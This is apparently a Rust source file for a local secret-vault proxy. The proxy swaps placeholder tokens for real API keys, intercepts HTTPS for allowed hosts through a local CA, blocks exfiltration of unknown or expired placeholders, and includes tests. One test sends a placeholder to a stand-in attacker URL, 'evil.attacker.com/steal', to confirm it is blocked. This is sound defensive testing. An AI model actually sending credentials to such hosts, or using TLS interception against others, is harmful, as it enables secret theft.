use std::convert::Infallible;
use std::sync::atomic::Ordering;
use std::sync::Arc;

use axum::body::{Body, Bytes};
use axum::http::{Method, Response, StatusCode};
use axum::response::IntoResponse;
use axum::{Json, Router};
use base64::engine::general_purpose::STANDARD;
use base64::Engine;
use http_body_util::BodyExt;
use hyper::body::Incoming;
use hyper::server::conn::http1;
use hyper::service::service_fn;
use hyper::Request;
use hyper_util::rt::TokioIo;
use tokio::net::{TcpListener, TcpStream};
use tokio_rustls::TlsAcceptor;
use tower::ServiceExt;

use crate::ca::ensure_rustls_provider;
use crate::{
    find_placeholder_extended, normalize_allowed_host, now_unix, redact_and_build_response,
    refresh_oauth_entry, strip_basic_prefix, ProxyState,
};

/// Serves the combined Veyl reverse proxy, sync router, plain HTTP forward proxy,
/// and strict host-gated HTTPS CONNECT proxy on a single TCP listener.
pub async fn serve_proxy_with_connect(
    listener: TcpListener,
    state: Arc<ProxyState>,
    app: Router,
) -> std::io::Result<()> {
    let (_tx, rx) = tokio::sync::oneshot::channel();
    serve_proxy_with_connect_shutdown(listener, state, app, rx).await
}

/// Serves the combined proxy until `shutdown` resolves or the sender is dropped.
pub async fn serve_proxy_with_connect_shutdown(
    listener: TcpListener,
    state: Arc<ProxyState>,
    app: Router,
    mut shutdown: tokio::sync::oneshot::Receiver<()>,
) -> std::io::Result<()> {
    ensure_rustls_provider();
    loop {
        tokio::select! {
            biased;
            _ = &mut shutdown => break,
            res = listener.accept() => {
                let (stream, peer_addr) = res?;
                spawn_proxy_connection(stream, peer_addr.ip().is_loopback(), state.clone(), app.clone());
            }
        }
    }
    Ok(())
}

fn spawn_proxy_connection(
    stream: TcpStream,
    is_loopback: bool,
    state: Arc<ProxyState>,
    app: Router,
) {
    tokio::spawn(async move {
        let io = TokioIo::new(stream);
        let svc = service_fn(move |req| {
            dispatch_connection_request(req, is_loopback, state.clone(), app.clone())
        });
        let _ = http1::Builder::new()
            .preserve_header_case(true)
            .serve_connection(io, svc)
            .with_upgrades()
            .await;
    });
}

/// Strict LAN security allowlist when the daemon listens on `0.0.0.0:4789`.
/// Non-loopback LAN peers may ONLY access health metadata, approval decisions,
/// E2EE remote-unlock endpoints, and LAN sync routes — NEVER local MCP/proxy/item endpoints.
pub(crate) fn is_lan_allowed_request(method: &Method, path: &str) -> bool {
    if method == Method::GET && path == "/_veyl/health" {
        return true;
    }
    if method == Method::GET && path == "/_veyl/approvals" {
        return true;
    }
    if method == Method::POST
        && path.starts_with("/_veyl/approvals/")
        && path.ends_with("/decide")
    {
        return true;
    }
    if method == Method::POST && path == "/_veyl/unlock/challenge" {
        return true;
    }
    if method == Method::GET && path == "/_veyl/unlock/challenges" {
        return true;
    }
    if method == Method::GET && path.starts_with("/_veyl/unlock/challenge/") {
        return true;
    }
    if method == Method::POST
        && path.starts_with("/_veyl/unlock/challenge/")
        && path.ends_with("/approve")
    {
        return true;
    }
    if path.starts_with("/_veyl/sync/") || path == "/_veyl/sync" {
        return true;
    }
    false
}

async fn dispatch_connection_request(
    req: Request<Incoming>,
    is_loopback: bool,
    state: Arc<ProxyState>,
    app: Router,
) -> Result<Response<Body>, Infallible> {
    if !is_loopback {
        if req.method() == Method::CONNECT || req.uri().scheme().is_some() {
            return Ok((
                StatusCode::FORBIDDEN,
                Json(serde_json::json!({ "error": "proxy forwarding is restricted to localhost" })),
            )
                .into_response());
        }
        if !is_lan_allowed_request(req.method(), req.uri().path()) {
            return Ok((
                StatusCode::FORBIDDEN,
                Json(serde_json::json!({
                    "error": "endpoint is restricted to localhost (LAN peers may only access approvals, E2EE remote unlock, and sync)"
                })),
            )
                .into_response());
        }
    }

    if req.method() == Method::CONNECT {
        return Ok(handle_connect_request(req, state).await);
    }

    if req.uri().scheme().is_some() {
        let target_host = normalize_allowed_host(req.uri().host().unwrap_or_default());
        let target_port = req.uri().port_u16().unwrap_or(80);
        return Ok(handle_forward_http_request(req, state, target_host, target_port, false).await);
    }

    let mut axum_req = req.map(Body::new);
    axum_req.headers_mut().remove("x-kuropass-peer-loopback");
    axum_req.headers_mut().insert(
        axum::http::header::HeaderName::from_static("x-kuropass-peer-loopback"),
        axum::http::HeaderValue::from_static(if is_loopback { "1" } else { "0" }),
    );
    let resp = app
        .oneshot(axum_req)
        .await
        .unwrap_or_else(|_| StatusCode::INTERNAL_SERVER_ERROR.into_response());
    Ok(resp)
}

async fn handle_connect_request(req: Request<Incoming>, state: Arc<ProxyState>) -> Response<Body> {
    let Some(authority) = req.uri().authority().cloned() else {
        return (
            StatusCode::BAD_REQUEST,
            Json(serde_json::json!({ "error": "missing CONNECT authority" })),
        )
            .into_response();
    };

    let host_raw = authority.host();
    let host_lower = normalize_allowed_host(host_raw);
    let port = authority.port_u16().unwrap_or(443);
    let connect_addr = if authority.port().is_some() {
        authority.as_str().to_string()
    } else if host_raw.contains(':') && !host_raw.starts_with('[') {
        format!("[{host_raw}]:{port}")
    } else {
        format!("{host_raw}:{port}")
    };

    if !state.should_intercept_host(&host_lower).await {
        let mut upstream = match TcpStream::connect(&connect_addr).await {
            Ok(s) => s,
            Err(e) => {
                return (
                    StatusCode::BAD_GATEWAY,
                    Json(serde_json::json!({ "error": format!("tunnel connect failed: {e}") })),
                )
                    .into_response();
            }
        };
        state.passthrough_tunnels.fetch_add(1, Ordering::Relaxed);
        tokio::spawn(async move {
            if let Ok(upgraded) = hyper::upgrade::on(req).await {
                let mut client_io = TokioIo::new(upgraded);
                let _ = tokio::io::copy_bidirectional(&mut client_io, &mut upstream).await;
            }
        });
        return Response::new(Body::empty());
    }

    let Some(ca) = state.local_ca.read().await.clone() else {
        return (
            StatusCode::SERVICE_UNAVAILABLE,
            Json(serde_json::json!({ "error": "local Root CA not initialized" })),
        )
            .into_response();
    };

    let server_cfg = match ca.server_config_for_host(&host_lower).await {
        Ok(cfg) => cfg,
        Err(e) => {
            return (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(serde_json::json!({ "error": format!("leaf cert error: {e}") })),
            )
                .into_response();
        }
    };

    state.connect_intercepted.fetch_add(1, Ordering::Relaxed);
    tokio::spawn(async move {
        let Ok(upgraded) = hyper::upgrade::on(req).await else {
            return;
        };
        let Ok(tls_stream) = TlsAcceptor::from(server_cfg)
            .accept(TokioIo::new(upgraded))
            .await
        else {
            return;
        };
        let st = state.clone();
        let host = host_lower;
        let svc = service_fn(move |inner_req| {
            let st2 = st.clone();
            let h2 = host.clone();
            async move {
                Ok::<_, Infallible>(
                    handle_forward_http_request(inner_req, st2, h2, port, true).await,
                )
            }
        });
        let _ = http1::Builder::new()
            .preserve_header_case(true)
            .serve_connection(TokioIo::new(tls_stream), svc)
            .await;
    });

    Response::new(Body::empty())
}

async fn handle_forward_http_request(
    req: Request<Incoming>,
    state: Arc<ProxyState>,
    target_host: String,
    target_port: u16,
    is_https: bool,
) -> Response<Body> {
    let (parts, incoming_body) = req.into_parts();
    let method = parts.method;
    let uri = parts.uri;
    let headers = parts.headers;

    let body_bytes: Bytes = match incoming_body.collect().await {
        Ok(collected) => collected.to_bytes(),
        Err(e) => {
            return (
                StatusCode::BAD_REQUEST,
                Json(serde_json::json!({ "error": format!("failed to read request body: {e}") })),
            )
                .into_response();
        }
    };

    let path = if uri.path().is_empty() {
        "/"
    } else {
        uri.path()
    };

    state.total_requests.fetch_add(1, Ordering::Relaxed);

    if let Some(ph) = find_placeholder_extended(&headers, &uri, &body_bytes) {
        let lease_opt = state.placeholders.read().await.get(&ph).cloned();
        let Some(lease) = lease_opt else {
            state.blocked_exfils.fetch_add(1, Ordering::Relaxed);
            state
                .record_audit(
                    "veyl-proxy",
                    "exfil_blocked",
                    None,
                    Some(&target_host),
                    Some(method.as_str()),
                    Some(path),
                    Some(403),
                    "unknown placeholder rejected by forward proxy",
                )
                .await;
            return (
                StatusCode::FORBIDDEN,
                Json(serde_json::json!({ "error": "Veyl Exfiltration Blocked: unknown placeholder" })),
            )
                .into_response();
        };

        if lease.expires_at <= now_unix() {
            state.blocked_exfils.fetch_add(1, Ordering::Relaxed);
            state
                .record_audit(
                    "veyl-proxy",
                    "exfil_blocked",
                    Some(&lease.item_id),
                    Some(&target_host),
                    Some(method.as_str()),
                    Some(path),
                    Some(403),
                    "expired placeholder rejected by forward proxy",
                )
                .await;
            return (
                StatusCode::FORBIDDEN,
                Json(serde_json::json!({ "error": "Veyl Exfiltration Blocked: placeholder lease expired" })),
            )
                .into_response();
        }

        let Some(mut entry) = state.routes.read().await.get(&lease.route_alias).cloned() else {
            return (
                StatusCode::FORBIDDEN,
                Json(serde_json::json!({ "error": "Veyl Exfiltration Blocked: route unavailable" })),
            )
                .into_response();
        };

        let body_json: Option<serde_json::Value> = if !body_bytes.is_empty() {
            serde_json::from_slice(&body_bytes).ok()
        } else {
            None
        };

        if let Err(deny_resp) = state
            .evaluate_and_authorize_request(
                &entry,
                method.as_str(),
                &target_host,
                path,
                body_json.as_ref(),
            )
            .await
        {
            return deny_resp;
        }

        if entry.is_oauth {
            if let Some(exp) = entry.expires_at {
                if exp <= now_unix() + 30 {
                    if let Err(e) = refresh_oauth_entry(&state, &mut entry).await {
                        return (
                            StatusCode::BAD_GATEWAY,
                            Json(serde_json::json!({ "error": format!("oauth refresh failed: {e}") })),
                        )
                            .into_response();
                    }
                }
            }
        }

        let query_rewritten = uri
            .query()
            .map(|q| q.replace(&lease.placeholder, &entry.secret_value));
        let target_url = build_forward_upstream_url(
            is_https,
            &target_host,
            target_port,
            path,
            query_rewritten.as_deref(),
            Some(&entry.upstream_base_url),
        );

        let req_method = reqwest::Method::from_bytes(method.as_str().as_bytes())
            .unwrap_or(reqwest::Method::GET);
        let mut builder = state.http_client.request(req_method, &target_url);

        for (name, val) in headers.iter() {
            let lower = name.as_str().to_ascii_lowercase();
            if is_skipped_request_header(&lower) {
                continue;
            }
            if let Ok(s) = val.to_str() {
                let swapped =
                    substitute_header_value(name.as_str(), s, &lease.placeholder, &entry.secret_value);
                builder = builder.header(name.as_str(), swapped);
            }
        }

        let forwarded_body = match std::str::from_utf8(&body_bytes) {
            Ok(txt) if txt.contains(&lease.placeholder) => {
                txt.replace(&lease.placeholder, &entry.secret_value).into_bytes()
            }
            _ => body_bytes.to_vec(),
        };
        if !forwarded_body.is_empty() {
            builder = builder.body(forwarded_body);
        }

        let upstream_res = match builder.send().await {
            Ok(r) => r,
            Err(e) => {
                return (
                    StatusCode::BAD_GATEWAY,
                    Json(serde_json::json!({ "error": format!("upstream error: {e}") })),
                )
                    .into_response();
            }
        };

        let status = StatusCode::from_u16(upstream_res.status().as_u16()).unwrap_or(StatusCode::OK);
        let upstream_headers = upstream_res.headers().clone();
        let resp_bytes = upstream_res.bytes().await.unwrap_or_default();

        let mut seeds = vec![(lease.route_alias.clone(), entry.secret_value.clone())];
        if let Some(ref rt) = entry.refresh_token {
            seeds.push((format!("{}_refresh", lease.route_alias), rt.clone()));
        }

        state
            .record_audit(
                "veyl-proxy",
                "proxy_allow",
                Some(&entry.item_id),
                Some(&target_host),
                Some(method.as_str()),
                Some(path),
                Some(i64::from(status.as_u16())),
                if is_https {
                    "ok_connect"
                } else {
                    "ok_forward_http"
                },
            )
            .await;

        return redact_and_build_response(status, &upstream_headers, &resp_bytes, &seeds);
    }

    // Request carried no placeholder: forward transparently without injecting any vault secrets.
    let target_url =
        build_forward_upstream_url(is_https, &target_host, target_port, path, uri.query(), None);
    let req_method =
        reqwest::Method::from_bytes(method.as_str().as_bytes()).unwrap_or(reqwest::Method::GET);
    let mut builder = state.http_client.request(req_method, &target_url);
    for (name, val) in headers.iter() {
        let lower = name.as_str().to_ascii_lowercase();
        if is_skipped_request_header(&lower) {
            continue;
        }
        if let Ok(s) = val.to_str() {
            builder = builder.header(name.as_str(), s);
        }
    }
    if !body_bytes.is_empty() {
        builder = builder.body(body_bytes.to_vec());
    }
    let upstream_res = match builder.send().await {
        Ok(r) => r,
        Err(e) => {
            return (
                StatusCode::BAD_GATEWAY,
                Json(serde_json::json!({ "error": format!("upstream error: {e}") })),
            )
                .into_response();
        }
    };
    let status = StatusCode::from_u16(upstream_res.status().as_u16()).unwrap_or(StatusCode::OK);
    let upstream_headers = upstream_res.headers().clone();
    let resp_bytes = upstream_res.bytes().await.unwrap_or_default();
    redact_and_build_response(status, &upstream_headers, &resp_bytes, &[])
}

fn is_skipped_request_header(lower: &str) -> bool {
    matches!(
        lower,
        "host"
            | "content-length"
            | "connection"
            | "proxy-connection"
            | "proxy-authorization"
            | "transfer-encoding"
            | "accept-encoding"
            | "te"
            | "trailers"
            | "upgrade"
    )
}

fn substitute_header_value(name: &str, raw_val: &str, placeholder: &str, secret: &str) -> String {
    if raw_val.contains(placeholder) {
        return raw_val.replace(placeholder, secret);
    }
    if name.eq_ignore_ascii_case("authorization") {
        if let Some(b64_part) = strip_basic_prefix(raw_val) {
            if let Ok(decoded_bytes) = STANDARD.decode(b64_part.trim()) {
                if let Ok(decoded) = std::str::from_utf8(&decoded_bytes) {
                    if decoded.contains(placeholder) {
                        let replaced = decoded.replace(placeholder, secret);
                        return format!("Basic {}", STANDARD.encode(replaced.as_bytes()));
                    }
                }
            }
        }
    }
    raw_val.to_string()
}

fn is_loopback_host(host: &str) -> bool {
    matches!(host, "127.0.0.1" | "localhost" | "::1")
}

fn format_host_port(host: &str, port: u16, is_https: bool) -> String {
    let default_port = if is_https { 443 } else { 80 };
    let bracketed = if host.contains(':') && !host.starts_with('[') {
        format!("[{host}]")
    } else {
        host.to_string()
    };
    if port == default_port {
        bracketed
    } else {
        format!("{bracketed}:{port}")
    }
}

fn build_forward_upstream_url(
    is_https: bool,
    target_host: &str,
    target_port: u16,
    path: &str,
    query: Option<&str>,
    route_upstream_base: Option<&str>,
) -> String {
    let q_suffix = query
        .filter(|q| !q.is_empty())
        .map(|q| format!("?{q}"))
        .unwrap_or_default();

    if is_https && is_loopback_host(target_host) {
        if let Some(base) = route_upstream_base {
            if let Ok(parsed) = reqwest::Url::parse(base) {
                if parsed.scheme() == "http" {
                    if let Some(u_host) = parsed.host_str() {
                        let u_host_norm = normalize_allowed_host(u_host);
                        let u_port = parsed.port_or_known_default().unwrap_or(80);
                        if is_loopback_host(&u_host_norm) && u_port == target_port {
                            return format!(
                                "{}{}{}",
                                base.trim_end_matches('/'),
                                path,
                                q_suffix
                            );
                        }
                    }
                }
            }
        }
    }

    let scheme = if is_https { "https" } else { "http" };
    let authority = format_host_port(target_host, target_port, is_https);
    format!("{scheme}://{authority}{path}{q_suffix}")
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::sync::atomic::AtomicU64;

    use crate::{build_router, ProxyRouteEntry};
    use rcgen::{
        BasicConstraints, Certificate, CertificateParams, DistinguishedName, DnType,
        ExtendedKeyUsagePurpose, Ia5String, IsCa, KeyPair, KeyUsagePurpose, SanType,
    };
    use rustls::ServerConfig;
    use rustls_pki_types::{CertificateDer, PrivateKeyDer, PrivatePkcs8KeyDer};
    use tempfile::tempdir;
    use tokio::sync::Mutex;
    use veyl_store::{InjectMode, PolicyAction, PolicyRule};

    fn make_test_upstream_cert(san_host: &str) -> (String, Arc<ServerConfig>) {
        ensure_rustls_provider();
        let ca_key = KeyPair::generate().unwrap();
        let mut ca_params = CertificateParams::default();
        ca_params.is_ca = IsCa::Ca(BasicConstraints::Constrained(0));
        ca_params.key_usages = vec![KeyUsagePurpose::KeyCertSign, KeyUsagePurpose::CrlSign];
        ca_params.use_authority_key_identifier_extension = true;
        let mut ca_dn = DistinguishedName::new();
        ca_dn.push(DnType::CommonName, "Upstream Test CA");
        ca_params.distinguished_name = ca_dn;
        let ca_cert: Certificate = ca_params.self_signed(&ca_key).unwrap();

        let leaf_key = KeyPair::generate().unwrap();
        let mut leaf_params = CertificateParams::default();
        leaf_params.is_ca = IsCa::ExplicitNoCa;
        leaf_params.use_authority_key_identifier_extension = true;
        leaf_params.extended_key_usages = vec![ExtendedKeyUsagePurpose::ServerAuth];
        leaf_params.key_usages = vec![KeyUsagePurpose::DigitalSignature];
        leaf_params.subject_alt_names = vec![if let Ok(ip) = san_host.parse::<std::net::IpAddr>() {
            SanType::IpAddress(ip)
        } else {
            SanType::DnsName(Ia5String::try_from(san_host.to_string()).unwrap())
        }];
        let leaf_cert = leaf_params.signed_by(&leaf_key, &ca_cert, &ca_key).unwrap();

        let ca_der: CertificateDer<'static> = ca_cert.der().clone();
        let leaf_der: CertificateDer<'static> = leaf_cert.der().clone();
        let key_der = PrivateKeyDer::Pkcs8(PrivatePkcs8KeyDer::from(leaf_key.serialize_der()));

        let mut cfg =
            ServerConfig::builder_with_provider(Arc::new(crate::ca::ring_crypto_provider()))
                .with_safe_default_protocol_versions()
                .unwrap()
                .with_no_client_auth()
                .with_single_cert(vec![leaf_der, ca_der], key_der)
                .unwrap();
        cfg.alpn_protocols = vec![b"http/1.1".to_vec()];
        (ca_cert.pem(), Arc::new(cfg))
    }

    async fn spawn_tls_upstream(
        tls_cfg: Arc<ServerConfig>,
        seen_auths: Arc<Mutex<Vec<String>>>,
        hits: Arc<AtomicU64>,
    ) -> u16 {
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let port = listener.local_addr().unwrap().port();
        let acceptor = TlsAcceptor::from(tls_cfg);
        tokio::spawn(async move {
            loop {
                let Ok((tcp, _)) = listener.accept().await else {
                    break;
                };
                let acc = acceptor.clone();
                let auths = seen_auths.clone();
                let hit_cnt = hits.clone();
                tokio::spawn(async move {
                    let Ok(tls) = acc.accept(tcp).await else {
                        return;
                    };
                    let svc = service_fn(move |req: Request<Incoming>| {
                        let auths_inner = auths.clone();
                        let hc = hit_cnt.clone();
                        async move {
                            hc.fetch_add(1, Ordering::Relaxed);
                            let auth = req
                                .headers()
                                .get("authorization")
                                .and_then(|v| v.to_str().ok())
                                .unwrap_or("")
                                .to_string();
                            let path = req.uri().path().to_string();
                            auths_inner.lock().await.push(auth.clone());
                            let resp = Response::builder()
                                .status(200)
                                .header("content-type", "application/json")
                                .header("x-echo-auth", &auth)
                                .body(Body::from(
                                    serde_json::json!({
                                        "ok": true,
                                        "path": path,
                                        "echo": auth,
                                        "blind": "blind_ok"
                                    })
                                    .to_string(),
                                ))
                                .unwrap();
                            Ok::<_, Infallible>(resp)
                        }
                    });
                    let _ = http1::Builder::new()
                        .serve_connection(TokioIo::new(tls), svc)
                        .await;
                });
            }
        });
        port
    }

    #[tokio::test]
    async fn connect_selective_mitm_swaps_placeholder_and_redacts_response() {
        let (upstream_ca_pem, upstream_tls_cfg) = make_test_upstream_cert("127.0.0.1");
        let seen_auths = Arc::new(Mutex::new(Vec::new()));
        let hits = Arc::new(AtomicU64::new(0));
        let upstream_port =
            spawn_tls_upstream(upstream_tls_cfg, seen_auths.clone(), hits.clone()).await;

        let ca_dir = tempdir().unwrap();
        let local_ca = crate::LocalCa::load_or_create(ca_dir.path()).unwrap();

        let upstream_http = reqwest::Client::builder()
            .no_proxy()
            .add_root_certificate(
                reqwest::Certificate::from_pem(upstream_ca_pem.as_bytes()).unwrap(),
            )
            .build()
            .unwrap();
        let state = ProxyState::with_http_client(None, true, upstream_http);
        state.attach_local_ca(local_ca.clone()).await;
        state
            .register_route(ProxyRouteEntry {
                route_alias: "stripe_tls".into(),
                item_id: "item-stripe-tls".into(),
                title: "Stripe TLS".into(),
                project: None,
                env: "dev".into(),
                inject_mode: InjectMode::Header,
                header_name: Some("Authorization".into()),
                header_prefix: Some("Bearer ".into()),
                allowed_hosts: vec![format!("127.0.0.1:{upstream_port}")],
                rules: vec![PolicyRule {
                    methods: vec!["GET".into(), "POST".into()],
                    path_prefix: "/".into(),
                    action: PolicyAction::Allow,
                    max_ttl_sec: 3600,
                    body_constraints: vec![],
                }],
                upstream_base_url: format!("https://127.0.0.1:{upstream_port}"),
                secret_value: "sk_test_STRIPE_REAL_SECRET_XYZ".into(),
                env_var: None,
                risk_tier: None,
                is_oauth: false,
                client_id: None,
                token_url: None,
                refresh_token: None,
                expires_at: None,
            })
            .await;

        let lease = state.mint_lease("stripe_tls", 300).await.unwrap();

        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let proxy_addr = listener.local_addr().unwrap();
        let app = build_router(state.clone());
        tokio::spawn(serve_proxy_with_connect(listener, state.clone(), app));

        let client = reqwest::Client::builder()
            .proxy(reqwest::Proxy::all(format!("http://{proxy_addr}")).unwrap())
            .tls_built_in_root_certs(false)
            .add_root_certificate(
                reqwest::Certificate::from_pem(local_ca.ca_cert_pem().as_bytes()).unwrap(),
            )
            .build()
            .unwrap();

        // 1. Bearer placeholder over HTTPS CONNECT
        let r1 = client
            .post(format!("https://127.0.0.1:{upstream_port}/v1/charges"))
            .header("Authorization", format!("Bearer {}", lease.placeholder))
            .send()
            .await
            .unwrap();
        assert_eq!(r1.status(), StatusCode::OK);
        assert_eq!(
            r1.headers()
                .get("content-type")
                .and_then(|v| v.to_str().ok()),
            Some("application/json")
        );
        let h1 = r1
            .headers()
            .get("x-echo-auth")
            .and_then(|v| v.to_str().ok())
            .unwrap()
            .to_string();
        assert!(!h1.contains("sk_test_STRIPE_REAL_SECRET_XYZ"));
        assert!(h1.contains("[REDACTED:veyl:stripe_tls]"));
        let b1 = r1.text().await.unwrap();
        assert!(!b1.contains("sk_test_STRIPE_REAL_SECRET_XYZ"));
        assert!(b1.contains("[REDACTED:veyl:stripe_tls]"));

        // 2. HTTP Basic Auth placeholder (Stripe style `-u sk_test_...:`)
        let basic_ph = STANDARD.encode(format!("{}:", lease.placeholder));
        let r2 = client
            .post(format!("https://127.0.0.1:{upstream_port}/v1/charges"))
            .header("Authorization", format!("Basic {basic_ph}"))
            .send()
            .await
            .unwrap();
        assert_eq!(r2.status(), StatusCode::OK);
        let b2 = r2.text().await.unwrap();
        assert!(!b2.contains("sk_test_STRIPE_REAL_SECRET_XYZ"));

        let recorded = seen_auths.lock().await;
        assert_eq!(recorded.len(), 2);
        assert_eq!(recorded[0], "Bearer sk_test_STRIPE_REAL_SECRET_XYZ");
        let expected_basic = STANDARD.encode("sk_test_STRIPE_REAL_SECRET_XYZ:");
        assert_eq!(recorded[1], format!("Basic {expected_basic}"));
        assert!(state.connect_intercepted.load(Ordering::Relaxed) >= 1);
    }

    #[tokio::test]
    async fn connect_non_allowed_host_is_blind_tcp_passthrough() {
        let (upstream_ca_pem, upstream_tls_cfg) = make_test_upstream_cert("localhost");
        let seen_auths = Arc::new(Mutex::new(Vec::new()));
        let hits = Arc::new(AtomicU64::new(0));
        let upstream_port =
            spawn_tls_upstream(upstream_tls_cfg, seen_auths.clone(), hits.clone()).await;

        let ca_dir = tempdir().unwrap();
        let local_ca = crate::LocalCa::load_or_create(ca_dir.path()).unwrap();
        let state = ProxyState::new(None, true);
        state.attach_local_ca(local_ca).await;
        // Register only api.stripe.com; localhost is NOT in allowed_hosts.
        state
            .register_route(ProxyRouteEntry {
                route_alias: "stripe_prod".into(),
                item_id: "item-stripe".into(),
                title: "Stripe Prod".into(),
                project: None,
                env: "prod".into(),
                inject_mode: InjectMode::Header,
                header_name: Some("Authorization".into()),
                header_prefix: Some("Bearer ".into()),
                allowed_hosts: vec!["api.stripe.com".into()],
                rules: vec![],
                upstream_base_url: "https://api.stripe.com".into(),
                secret_value: "sk_live_NEVER_TOUCH".into(),
                env_var: None,
                risk_tier: None,
                is_oauth: false,
                client_id: None,
                token_url: None,
                refresh_token: None,
                expires_at: None,
            })
            .await;

        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let proxy_addr = listener.local_addr().unwrap();
        let app = build_router(state.clone());
        tokio::spawn(serve_proxy_with_connect(listener, state.clone(), app));

        // Client trusts ONLY UpstreamCa (NOT LocalCa!), proving zero MITM on passthrough host.
        let client = reqwest::Client::builder()
            .proxy(reqwest::Proxy::all(format!("http://{proxy_addr}")).unwrap())
            .tls_built_in_root_certs(false)
            .add_root_certificate(
                reqwest::Certificate::from_pem(upstream_ca_pem.as_bytes()).unwrap(),
            )
            .build()
            .unwrap();

        let resp = client
            .get(format!("https://localhost:{upstream_port}/ping"))
            .send()
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::OK);
        let text = resp.text().await.unwrap();
        assert!(text.contains("blind_ok"), "{text}");
        assert_eq!(state.passthrough_tunnels.load(Ordering::Relaxed), 1);
        assert_eq!(state.connect_intercepted.load(Ordering::Relaxed), 0);
        assert_eq!(hits.load(Ordering::Relaxed), 1);
    }

    #[tokio::test]
    async fn connect_blocks_cross_host_exfil_and_plain_http_exfil() {
        let (_upstream_ca_pem, upstream_tls_cfg) = make_test_upstream_cert("127.0.0.1");
        let seen_auths = Arc::new(Mutex::new(Vec::new()));
        let hits = Arc::new(AtomicU64::new(0));
        let upstream_port =
            spawn_tls_upstream(upstream_tls_cfg, seen_auths.clone(), hits.clone()).await;

        let ca_dir = tempdir().unwrap();
        let local_ca = crate::LocalCa::load_or_create(ca_dir.path()).unwrap();
        let state = ProxyState::new(None, true);
        state.attach_local_ca(local_ca.clone()).await;

        state
            .register_route(ProxyRouteEntry {
                route_alias: "local_api".into(),
                item_id: "item-local".into(),
                title: "Local API".into(),
                project: None,
                env: "dev".into(),
                inject_mode: InjectMode::Header,
                header_name: Some("Authorization".into()),
                header_prefix: Some("Bearer ".into()),
                allowed_hosts: vec!["127.0.0.1".into()],
                rules: vec![PolicyRule {
                    methods: vec!["POST".into()],
                    path_prefix: "/".into(),
                    action: PolicyAction::Allow,
                    max_ttl_sec: 300,
                    body_constraints: vec![],
                }],
                upstream_base_url: format!("https://127.0.0.1:{upstream_port}"),
                secret_value: "sk_local_only".into(),
                env_var: None,
                risk_tier: None,
                is_oauth: false,
                client_id: None,
                token_url: None,
                refresh_token: None,
                expires_at: None,
            })
            .await;

        state
            .register_route(ProxyRouteEntry {
                route_alias: "openai_api".into(),
                item_id: "item-openai".into(),
                title: "OpenAI API".into(),
                project: None,
                env: "dev".into(),
                inject_mode: InjectMode::Header,
                header_name: Some("Authorization".into()),
                header_prefix: Some("Bearer ".into()),
                allowed_hosts: vec!["api.openai.com".into()],
                rules: vec![PolicyRule {
                    methods: vec!["POST".into()],
                    path_prefix: "/".into(),
                    action: PolicyAction::Allow,
                    max_ttl_sec: 300,
                    body_constraints: vec![],
                }],
                upstream_base_url: "https://api.openai.com".into(),
                secret_value: "sk-proj-SECRET_OPENAI_999".into(),
                env_var: None,
                risk_tier: None,
                is_oauth: false,
                client_id: None,
                token_url: None,
                refresh_token: None,
                expires_at: None,
            })
            .await;

        let openai_lease = state.mint_lease("openai_api", 300).await.unwrap();

        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let proxy_addr = listener.local_addr().unwrap();
        let app = build_router(state.clone());
        tokio::spawn(serve_proxy_with_connect(listener, state.clone(), app));

        let client = reqwest::Client::builder()
            .proxy(reqwest::Proxy::all(format!("http://{proxy_addr}")).unwrap())
            .tls_built_in_root_certs(false)
            .add_root_certificate(
                reqwest::Certificate::from_pem(local_ca.ca_cert_pem().as_bytes()).unwrap(),
            )
            .build()
            .unwrap();

        // 1. Plain HTTP exfil to attacker host
        let r_http = client
            .post("http://evil.attacker.com/steal")
            .header("Authorization", format!("Bearer {}", openai_lease.placeholder))
            .send()
            .await
            .unwrap();
        assert_eq!(r_http.status(), StatusCode::FORBIDDEN);
        let txt_http = r_http.text().await.unwrap();
        assert!(txt_http.contains("Veyl Exfiltration Blocked"), "{txt_http}");

        // 2. Cross-host exfil: sending OpenAI placeholder to intercepted 127.0.0.1 host
        let r_cross = client
            .post(format!("https://127.0.0.1:{upstream_port}/steal"))
            .header("Authorization", format!("Bearer {}", openai_lease.placeholder))
            .send()
            .await
            .unwrap();
        assert_eq!(r_cross.status(), StatusCode::FORBIDDEN);
        let txt_cross = r_cross.text().await.unwrap();
        assert!(txt_cross.contains("Veyl Exfiltration Blocked"), "{txt_cross}");

        assert_eq!(hits.load(Ordering::Relaxed), 0);
        assert!(state.blocked_exfils.load(Ordering::Relaxed) >= 2);
    }

    #[test]
    fn lan_allowlist_restricts_local_mcp_and_proxy_routes_to_loopback() {
        // Allowed for LAN mobile approvals, E2EE remote unlock, and sync
        assert!(is_lan_allowed_request(&Method::GET, "/_veyl/health"));
        assert!(is_lan_allowed_request(&Method::GET, "/_veyl/approvals"));
        assert!(is_lan_allowed_request(&Method::POST, "/_veyl/approvals/abc/decide"));
        assert!(is_lan_allowed_request(&Method::POST, "/_veyl/unlock/challenge"));
        assert!(is_lan_allowed_request(&Method::GET, "/_veyl/unlock/challenges"));
        assert!(is_lan_allowed_request(&Method::GET, "/_veyl/unlock/challenge/abc"));
        assert!(is_lan_allowed_request(&Method::POST, "/_veyl/unlock/challenge/abc/approve"));
        assert!(is_lan_allowed_request(&Method::POST, "/_veyl/sync/pull"));

        // Blocked for non-loopback LAN callers
        assert!(!is_lan_allowed_request(&Method::GET, "/_veyl/items"));
        assert!(!is_lan_allowed_request(&Method::GET, "/_veyl/routes"));
        assert!(!is_lan_allowed_request(&Method::GET, "/_veyl/projects"));
        assert!(!is_lan_allowed_request(&Method::GET, "/_veyl/project-context"));
        assert!(!is_lan_allowed_request(&Method::POST, "/_veyl/onboard"));
        assert!(!is_lan_allowed_request(&Method::POST, "/_veyl/items/metadata"));
        assert!(!is_lan_allowed_request(&Method::POST, "/_veyl/secrets/generate"));
        assert!(!is_lan_allowed_request(&Method::POST, "/_veyl/mcp/http"));
        assert!(!is_lan_allowed_request(&Method::POST, "/_veyl/leases"));
        assert!(!is_lan_allowed_request(&Method::GET, "/r/openai/v1/models"));
    }
}
